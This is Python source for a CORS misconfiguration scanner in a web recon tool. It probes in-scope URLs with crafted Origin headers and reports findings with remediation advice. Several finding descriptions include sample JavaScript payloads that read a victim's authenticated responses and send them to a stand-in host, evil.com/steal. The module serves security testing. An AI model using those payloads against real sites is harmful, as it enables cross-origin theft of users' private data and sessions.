"""
CORS misconfiguration scanner for WebRipper Recon.

Sends active HTTP requests with crafted Origin headers to detect
dangerous CORS configurations that allow cross-origin data theft.
"""

from __future__ import annotations

import asyncio
import ipaddress
import os
import re
import time
from datetime import datetime, timezone
from typing import Dict, List, Optional, Tuple
from urllib.parse import urljoin, urlparse

import aiohttp

from ..localhost_resolver import lab_connector
from ..ledger import aiohttp_trace_configs

from .base import BaseScanner
from .discovery import is_destructive_path
from .endpoints import (
    _RE_API_PATH,
    _RE_AXIOS_METHOD,
    _RE_FULL_API_URL,
    _RE_ROUTE_COMPONENT,
    _RE_ROUTE_PATH,
    _RE_SINGLE_ARG_CALL,
)
from ..models import Finding, ScanResult, Severity


_STATIC_EXTS = (
    ".js", ".mjs", ".cjs", ".css", ".map",
    ".png", ".jpg", ".jpeg", ".gif", ".webp", ".svg", ".ico", ".avif",
    ".woff", ".woff2", ".ttf", ".eot", ".otf",
    ".pdf", ".zip", ".tar", ".gz", ".mp4", ".mp3", ".webm",
)
_API_HINTS = (
    "/api", "/v1", "/v2", "/v3", "/graphql", "/rest",
    "/oauth", "/auth", "/user", "/data", "/fetch",
    "/checkout", "/profile", "/account", "/admin",
    "/settings", "/dashboard", "/backup", "/upload", "/search",
    ".json",
)
_TEMPLATE_PARAM_RE = re.compile(r"/:[a-zA-Z_][a-zA-Z0-9_]*")
_SCANNABLE_SOURCE_EXTS = (".js", ".mjs", ".cjs", ".html", ".htm")
_MAX_CORS_URLS = 30
_MAX_JS_READ_BYTES = 1_000_000


class CORSScanner(BaseScanner):
    """Probes for CORS misconfigurations via active Origin header testing."""

    @property
    def name(self) -> str:
        return "cors"

    @property
    def description(self) -> str:
        return "Tests for CORS misconfigurations that allow cross-origin data theft"

    def _effective_delay(self) -> float:
        """Return configured delay/rate-limit interval in seconds."""
        raw_delay = getattr(self._settings, "delay", 0.0)
        if not raw_delay:
            raw_delay = getattr(self._settings, "rate_limit_delay", 0.0)
        try:
            delay = float(raw_delay or 0.0)
        except (TypeError, ValueError):
            return 0.0
        return delay if delay > 0 else 0.0

    def _is_url_in_scope(self, url: str) -> bool:
        """Respect existing same_origin_only / include_external / multi_targets scope guards."""
        parsed = urlparse(url)
        if parsed.scheme.lower() not in ("http", "https") or not parsed.netloc:
            return False
        if getattr(self._settings, "include_external", False):
            return True

        allowed_urls: List[str] = []
        target_url = self._get_target_url()
        if target_url:
            allowed_urls.append(target_url)
        for mt in getattr(self._settings, "multi_targets", []) or []:
            if mt:
                allowed_urls.append(mt)
        if not allowed_urls:
            return True

        same_origin = bool(getattr(self._settings, "same_origin_only", True))
        req_netloc = parsed.netloc.lower()
        req_host = (parsed.hostname or "").lower()
        for base in allowed_urls:
            bp = urlparse(base)
            if not bp.netloc:
                continue
            if same_origin:
                if req_netloc == bp.netloc.lower():
                    return True
            else:
                base_host = (bp.hostname or "").lower()
                if base_host and (req_host == base_host or req_host.endswith("." + base_host)):
                    return True
        return False

    def _extract_paths_from_files(self) -> List[str]:
        """Extract candidate API/route paths from downloaded JS, HTML forms, and OpenAPI docs."""
        from .endpoints import EndpointScanner

        extracted: List[str] = []
        try:
            ep_res = EndpointScanner(self._report, self._settings).scan()
            for f in ep_res.findings:
                meta = f.metadata if isinstance(getattr(f, "metadata", None), dict) else {}
                if meta.get("type") == "graphql_operation":
                    continue
                cand = (
                    getattr(f, "url", "")
                    or meta.get("full_url", "")
                    or (f.title if isinstance(f.title, str) and f.title.startswith(("http://", "https://", "/")) else "")
                )
                if cand:
                    extracted.append(cand)
        except Exception:
            pass
        return extracted

    def _collect_urls_to_test(self, base_url: str, target_url: str) -> List[str]:
        """Collect scoped, deduplicated target URLs with API/JS/route endpoints prioritized."""
        urls_to_test: List[str] = []
        seen_norm: set = set()

        def _norm_key(u: str) -> str:
            return u.rstrip("/")

        def _resolve_candidate(raw_u: object) -> str:
            if not isinstance(raw_u, str):
                return ""
            u = raw_u.strip()
            if not u or u.startswith(("//", "data:", "blob:", "javascript:", "ws://", "wss://", "#")):
                return ""
            if "${" in u or "{" in u or "}" in u or _TEMPLATE_PARAM_RE.search(u):
                return ""
            if u.startswith("/"):
                u = urljoin(base_url.rstrip("/") + "/", u.lstrip("/"))
            return u.split("?")[0].split("#")[0]

        if target_url:
            clean_target = target_url.split("#")[0]
            if self._is_url_in_scope(clean_target):
                urls_to_test.append(clean_target)
                seen_norm.add(_norm_key(clean_target))
        if _norm_key(base_url) not in seen_norm and self._is_url_in_scope(base_url):
            urls_to_test.append(base_url)
            seen_norm.add(_norm_key(base_url))

        priority_candidates: List[str] = []
        general_candidates: List[str] = []

        def _consider_candidate(raw_u: object, content_type: str = "", force_priority: bool = False) -> None:
            u = _resolve_candidate(raw_u)
            if not u or not self._is_url_in_scope(u):
                return
            from .discovery import is_destructive_path
            if is_destructive_path(u):
                return  # never replay logout/stop/delete/DB-init actions
            nk = _norm_key(u)
            if nk in seen_norm:
                return
            up = urlparse(u)
            path_l = (up.path or "").lower()
            ct_l = (content_type or "").lower()
            if any(path_l.endswith(ext) for ext in _STATIC_EXTS):
                return
            is_api = force_priority or ("json" in ct_l) or any(h in path_l for h in _API_HINTS)
            if is_api:
                if u not in priority_candidates:
                    priority_candidates.append(u)
            else:
                if u not in general_candidates:
                    general_candidates.append(u)

        # 1. Dynamic captured network requests
        captured = getattr(self._report, "captured_requests", None) or []
        for req in captured:
            if isinstance(req, dict):
                _consider_candidate(req.get("url"), force_priority=True)

        # 2. Discovered endpoints and live probed paths from EndpointScanner / PathScanner
        if self._recon and hasattr(self._recon, "scan_results"):
            for sr in self._recon.scan_results:
                for f in getattr(sr, "findings", []) or []:
                    cat = getattr(f, "category", "")
                    if cat not in ("endpoints", "paths"):
                        continue
                    meta = f.metadata if isinstance(getattr(f, "metadata", None), dict) else {}
                    if meta.get("type") == "graphql_operation":
                        continue
                    title = getattr(f, "title", "")
                    cand_u = (
                        getattr(f, "url", "")
                        or meta.get("full_url", "")
                        or (title if isinstance(title, str) and title.startswith(("http://", "https://", "/")) else "")
                    )
                    _consider_candidate(
                        cand_u,
                        content_type=str(meta.get("content_type", "") or ""),
                        force_priority=(cat == "endpoints"),
                    )
                    for frm in (meta.get("forms") or []):
                        if isinstance(frm, dict) and frm.get("action"):
                            _consider_candidate(frm["action"], force_priority=(cat == "endpoints"))
                    for lp in (meta.get("link_params") or []):
                        if isinstance(lp, dict) and lp.get("url"):
                            _consider_candidate(lp["url"])

        # 3. Direct JS/HTML route extraction (skip redundant re-scan if EndpointScanner already ran)
        has_endpoint_results = bool(
            self._recon
            and hasattr(self._recon, "scan_results")
            and any(
                (getattr(sr, "scanner_name", "") or "").lower() == "endpoints"
                and isinstance(getattr(sr, "metadata", None), dict)
                and "total_unique_endpoints" in sr.metadata
                for sr in self._recon.scan_results
            )
        )
        if not has_endpoint_results:
            for js_path in self._extract_paths_from_files():
                _consider_candidate(js_path, force_priority=any(h in js_path.lower() for h in _API_HINTS))

        # 4. Crawled files & pages
        files = getattr(self._report, "files", None) or getattr(self._report, "downloaded_files", None) or []
        for f in files:
            if getattr(f, "error", ""):
                continue
            _consider_candidate(
                getattr(f, "url", ""),
                content_type=getattr(f, "content_type", "") or "",
            )

        pages = getattr(self._report, "pages", None) or []
        for p in pages:
            _consider_candidate(p)

        collect_cap = _MAX_CORS_URLS * 8 if getattr(
            self, "_perf_cache", None) else _MAX_CORS_URLS
        for cand in priority_candidates + general_candidates:
            if len(urls_to_test) >= collect_cap:
                break
            nk = _norm_key(cand)
            if nk not in seen_norm:
                seen_norm.add(nk)
                urls_to_test.append(cand)

        return urls_to_test

    def scan(self) -> ScanResult:
        start = time.time()
        parsed = urlparse(self._settings.url)
        scheme = (parsed.scheme or "https").lower()
        base = f"{scheme}://{parsed.netloc}" if parsed.netloc else ""
        host = parsed.hostname or parsed.netloc

        if not base or not host:
            self._log("No target URL/host to test for CORS")
            return self._build_result(start, target=self._settings.url)

        self._log(f"Testing CORS configuration on {base}")

        try:
            self._run_coro_sync(self._test_cors(base, host, scheme=scheme))
        except Exception as exc:
            self._log(f"CORS test error: {exc}")

        self._log(f"CORS scan complete: {len(self._findings)} findings")
        return self._build_result(start, target=base)

    async def _test_cors(self, base_url: str, host: str, scheme: Optional[str] = None) -> None:
        timeout_val = float(getattr(self._settings, "timeout", 30) or 30)
        timeout = aiohttp.ClientTimeout(total=timeout_val)
        delay = self._effective_delay()
        connector = lab_connector()
        headers = self._build_headers()
        proxy = self._get_proxy()

        parsed_base = urlparse(base_url)
        effective_scheme = (scheme or parsed_base.scheme or "https").lower()
        host_lower = (host or "").lower()
        target_url = (self._settings.url or "").split("#")[0]

        urls_to_test = self._collect_urls_to_test(base_url, target_url)
        from ..perf_cache import filter_new_candidates_capped
        urls_to_test = filter_new_candidates_capped(
            self, urls_to_test, key=lambda u: u.rstrip("/"),
            cap=_MAX_CORS_URLS)

        async with aiohttp.ClientSession(trust_env=True, 
            cookie_jar=aiohttp.CookieJar(unsafe=True),
            trace_configs=aiohttp_trace_configs(),
            timeout=timeout,
            connector=connector,
            headers=headers,
            max_line_size=131072,
            max_field_size=131072,
        ) as session:
            async def _probe_url(test_url: str) -> None:
                # Test 1: Arbitrary origin reflection (also checks wildcard + credentials)
                arbitrary_matched = await self._test_origin(
                    session, test_url, "https://evil-attacker.com", proxy, host_lower, probe_type="arbitrary"
                )

                # Test 2: Null origin
                if delay > 0:
                    await asyncio.sleep(delay)
                await self._test_origin(
                    session, test_url, "null", proxy, host_lower, probe_type="null"
                )

                # Short-circuit subdomain/prefix tests if arbitrary Origin is already reflected
                if arbitrary_matched:
                    return

                # Skip subdomain/prefix bypass probes for IP literals (e.g. ::1 -> evil.::1 is invalid)
                is_ip_host = False
                try:
                    ipaddress.ip_address(host_lower.strip("[]"))
                    is_ip_host = True
                except ValueError:
                    pass
                if is_ip_host:
                    return

                # Test 3: Subdomain of target
                if delay > 0:
                    await asyncio.sleep(delay)
                await self._test_origin(
                    session, test_url, f"{effective_scheme}://evil.{host_lower}", proxy, host_lower, probe_type="subdomain"
                )

                # Test 4: Prefix match bypass
                if delay > 0:
                    await asyncio.sleep(delay)
                await self._test_origin(
                    session, test_url, f"{effective_scheme}://{host_lower}.evil.com", proxy, host_lower, probe_type="prefix"
                )

            if delay > 0 or len(urls_to_test) <= 1:
                for idx, test_url in enumerate(urls_to_test):
                    if idx > 0 and delay > 0:
                        await asyncio.sleep(delay)
                    await _probe_url(test_url)
            else:
                sem = asyncio.Semaphore(min(6, len(urls_to_test)))

                async def _bounded_probe(test_url: str) -> None:
                    async with sem:
                        await _probe_url(test_url)

                await asyncio.gather(*(_bounded_probe(u) for u in urls_to_test), return_exceptions=True)

    async def _fetch_baseline_acao(
        self,
        session: aiohttp.ClientSession,
        url: str,
        proxy: Optional[str],
    ) -> Tuple[bool, str]:
        """Fetch URL without an Origin header to confirm dynamic ACAO reflection."""
        delay = self._effective_delay()
        if delay > 0:
            await asyncio.sleep(delay)
        try:
            async with session.get(url, proxy=proxy) as base_resp:
                return True, base_resp.headers.get("Access-Control-Allow-Origin", "").strip()
        except (aiohttp.ClientError, asyncio.TimeoutError, OSError):
            return False, ""

    @staticmethod
    def _build_verified_proof(
        url: str,
        origin: str,
        status: int,
        acao: str,
        acac: str,
        base_acao: str,
    ) -> Dict[str, object]:
        base_display = base_acao or "<none>"
        return {
            "validator": "cors",
            "verified_at": datetime.now(timezone.utc).isoformat(),
            "request": {
                "method": "GET",
                "url": url,
                "headers": {"Origin": origin},
                "verification_type": "differential_cors_origin_reflection",
            },
            "response": {
                "status": status,
                "access_control_allow_origin": acao,
                "access_control_allow_credentials": acac,
                "baseline_acao": base_display,
            },
            "observed_delta": (
                f"Origin '{origin}' was exactly reflected in Access-Control-Allow-Origin "
                f"with Access-Control-Allow-Credentials: true. "
                f"Baseline request without Origin header returned: '{base_display}'."
            ),
            "extra": {
                "origin_tested": origin,
                "credentials_allowed": True,
            },
        }

    async def _test_origin(
        self, session: aiohttp.ClientSession,
        url: str, origin: str, proxy: Optional[str], host: str,
        probe_type: str = "",
    ) -> bool:
        try:
            test_headers = {"Origin": origin}
            async with session.get(url, headers=test_headers, proxy=proxy) as resp:
                status = resp.status
                acao = resp.headers.get("Access-Control-Allow-Origin", "").strip()
                acac = resp.headers.get("Access-Control-Allow-Credentials", "").strip()
                has_creds = acac.lower() == "true"

                if not acao:
                    return False

                if not probe_type:
                    if origin == "null":
                        probe_type = "null"
                    elif origin == "https://evil-attacker.com":
                        probe_type = "arbitrary"
                    elif origin.endswith(".evil.com"):
                        probe_type = "prefix"
                    elif "://evil." in origin:
                        probe_type = "subdomain"

                async def _verify_reflection() -> Tuple[str, Dict[str, object]]:
                    meta_extra: Dict[str, object] = {
                        "origin_tested": origin,
                        "raw_acao": acao,
                        "raw_acac": acac,
                    }
                    if not has_creds:
                        meta_extra["credentials_allowed"] = False
                        return "POSSIBLE", meta_extra
                    base_ok, base_acao = await self._fetch_baseline_acao(session, url, proxy)
                    if base_ok and base_acao.lower() != acao.lower():
                        meta_extra["credentials_allowed"] = True
                        meta_extra["proof_attached"] = True
                        meta_extra["proof"] = self._build_verified_proof(
                            url=url,
                            origin=origin,
                            status=status,
                            acao=acao,
                            acac=acac,
                            base_acao=base_acao,
                        )
                        return "VERIFIED", meta_extra
                    meta_extra["credentials_allowed"] = True
                    meta_extra["validation_note"] = (
                        "Baseline request failed or returned the same Access-Control-Allow-Origin value; "
                        "not elevated to VERIFIED."
                    )
                    return "LIKELY", meta_extra

                creds_note = (
                    "with Access-Control-Allow-Credentials: true"
                    if has_creds
                    else "without Access-Control-Allow-Credentials: true (credentials not allowed)"
                )

                if probe_type == "null" and acao == "null":
                    confidence, proof_meta = await _verify_reflection()
                    self._add_finding(Finding(
                        severity=Severity.HIGH,
                        confidence=confidence,
                        category="cors",
                        title="CORS allows null Origin",
                        description=(
                            f"Server accepts 'null' as a valid origin {creds_note}."
                        ),
                        evidence=f"Origin: null → ACAO: {acao}, ACAC: {acac or '<none>'} ({creds_note})",
                        url=url,
                        remediation="Never whitelist 'null' as an allowed origin. Remove null from CORS configuration.",
                        metadata={
                            **proof_meta,
                            "exploit": (
                                "An attacker creates a sandboxed iframe: <iframe sandbox='allow-scripts' "
                                "src='data:text/html,<script>fetch(\"TARGET\",{credentials:\"include\"})"
                                ".then(r=>r.text()).then(d=>navigator.sendBeacon(\"https://evil.com/steal\",d))"
                                "</script>'> — The iframe's origin is 'null', which the server accepts. "
                                "The attacker reads the victim's authenticated data."
                            ),
                            "impact": "Cross-origin data theft, session hijacking, account information leakage",
                            "cwe": "CWE-942",
                            "owasp": "A05:2021 Security Misconfiguration",
                            "time_to_exploit": "~5 minutes",
                        },
                    ))
                    return True

                elif probe_type == "arbitrary" and acao == origin:
                    sev = Severity.CRITICAL if has_creds else Severity.HIGH
                    confidence, proof_meta = await _verify_reflection()
                    self._add_finding(Finding(
                        severity=sev,
                        confidence=confidence,
                        category="cors",
                        title="CORS reflects arbitrary Origin",
                        description=(
                            f"Server echoes back exact arbitrary Origin in Access-Control-Allow-Origin {creds_note}."
                        ),
                        evidence=f"Origin: {origin} → ACAO: {acao}, ACAC: {acac or '<none>'} ({creds_note})",
                        url=url,
                        remediation="Configure CORS to allow only specific trusted origins. Never reflect the Origin header blindly.",
                        metadata={
                            **proof_meta,
                            "exploit": (
                                "Attacker hosts evil.com with: fetch('TARGET/api/user/profile', "
                                "{credentials:'include'}).then(r=>r.json()).then(data=>"
                                "fetch('https://evil.com/steal',{method:'POST',body:JSON.stringify(data)})). "
                                "When a logged-in victim visits evil.com, the script makes authenticated requests "
                                "to the target and reads the full response — stealing private user data, tokens, "
                                "and session information."
                            ),
                            "impact": "Full cross-origin data theft — equivalent to XSS. Attacker reads any authenticated API response.",
                            "cwe": "CWE-942",
                            "owasp": "A05:2021 Security Misconfiguration",
                            "time_to_exploit": "~5 minutes",
                        },
                    ))
                    return True

                elif probe_type == "subdomain" and acao == origin:
                    confidence, proof_meta = await _verify_reflection()
                    self._add_finding(Finding(
                        severity=Severity.HIGH,
                        confidence=confidence,
                        category="cors",
                        title="CORS trusts arbitrary subdomains",
                        description=f"Server accepts subdomain {origin} as trusted origin {creds_note}.",
                        evidence=f"Origin: {origin} → ACAO: {acao}, ACAC: {acac or '<none>'} ({creds_note})",
                        url=url,
                        remediation="Validate the full origin against an allowlist, not just the domain suffix.",
                        metadata={
                            **proof_meta,
                            "exploit": (
                                "If ANY subdomain has an XSS vulnerability or can be taken over, the attacker "
                                "uses it to make cross-origin requests to the main app. Even a forgotten "
                                "old-blog.target.com with a WordPress XSS becomes a full data-theft vector."
                            ),
                            "impact": "Cross-origin data theft via subdomain compromise",
                            "cwe": "CWE-942",
                            "owasp": "A05:2021 Security Misconfiguration",
                            "time_to_exploit": "~15 minutes (requires subdomain XSS)",
                        },
                    ))
                    return True

                elif probe_type == "prefix" and acao == origin:
                    confidence, proof_meta = await _verify_reflection()
                    self._add_finding(Finding(
                        severity=Severity.HIGH,
                        confidence=confidence,
                        category="cors",
                        title="CORS prefix bypass — trusts target.com.evil.com",
                        description=f"Server validates origin by prefix match {creds_note}, allowing attacker-controlled domains.",
                        evidence=f"Origin: {origin} → ACAO: {acao}, ACAC: {acac or '<none>'} ({creds_note})",
                        url=url,
                        remediation="Use exact origin matching, not string prefix/suffix matching.",
                        metadata={
                            **proof_meta,
                            "exploit": (
                                "Attacker registers targetsite.com.evil.com. The server's regex matches "
                                "it as a 'trusted' origin because it starts with the target domain. "
                                "The attacker then reads authenticated responses from the real site."
                            ),
                            "impact": "Cross-origin data theft via domain confusion",
                            "cwe": "CWE-942",
                            "owasp": "A05:2021 Security Misconfiguration",
                            "time_to_exploit": "~10 minutes",
                        },
                    ))
                    return True

                # Check wildcard once per URL (consolidated with credentials check)
                if acao == "*" and probe_type == "arbitrary":
                    sev = Severity.HIGH if has_creds else Severity.MEDIUM
                    title_suffix = " with credentials enabled" if has_creds else ""
                    evidence = (
                        f"Origin: {origin} → ACAO: *, ACAC: {acac} "
                        "(invalid CORS spec combination: browsers reject credentials with wildcard '*')"
                        if has_creds
                        else f"Origin: {origin} → ACAO: *, ACAC: {acac or '<none>'} (wildcard without credentials)"
                    )
                    self._add_finding(Finding(
                        severity=sev,
                        confidence="POSSIBLE",
                        category="cors",
                        title=f"CORS wildcard (*){title_suffix} allows any origin: {urlparse(url).path or '/'}",
                        description=(
                            "Access-Control-Allow-Origin is set to *, allowing any website to read responses."
                            + (" Also enables Access-Control-Allow-Credentials: true, which is an invalid CORS specification combination; browsers reject credentials with wildcard '*'." if has_creds else " Credentials are not enabled.")
                        ),
                        evidence=evidence,
                        url=url,
                        remediation="Restrict CORS to specific trusted origins instead of using wildcard. Never combine wildcard ACAO with Allow-Credentials.",
                        metadata={
                            "origin_tested": origin,
                            "raw_acao": acao,
                            "raw_acac": acac,
                            "credentials_allowed": False,
                            "invalid_spec_combo": has_creds,
                            "exploit": (
                                "Any website can make requests and read responses. If the endpoint returns "
                                "non-public data, it's exposed. Note: browsers block credentials with wildcard, "
                                "so this is mainly a risk for APIs that don't require authentication."
                            ),
                            "impact": "Public data exposure to any origin. Lower risk if no sensitive data in responses.",
                            "cwe": "CWE-942",
                            "owasp": "A05:2021 Security Misconfiguration",
                            "time_to_exploit": "~2 minutes",
                        },
                    ))

        except (aiohttp.ClientError, asyncio.TimeoutError, OSError):
            pass
        return False
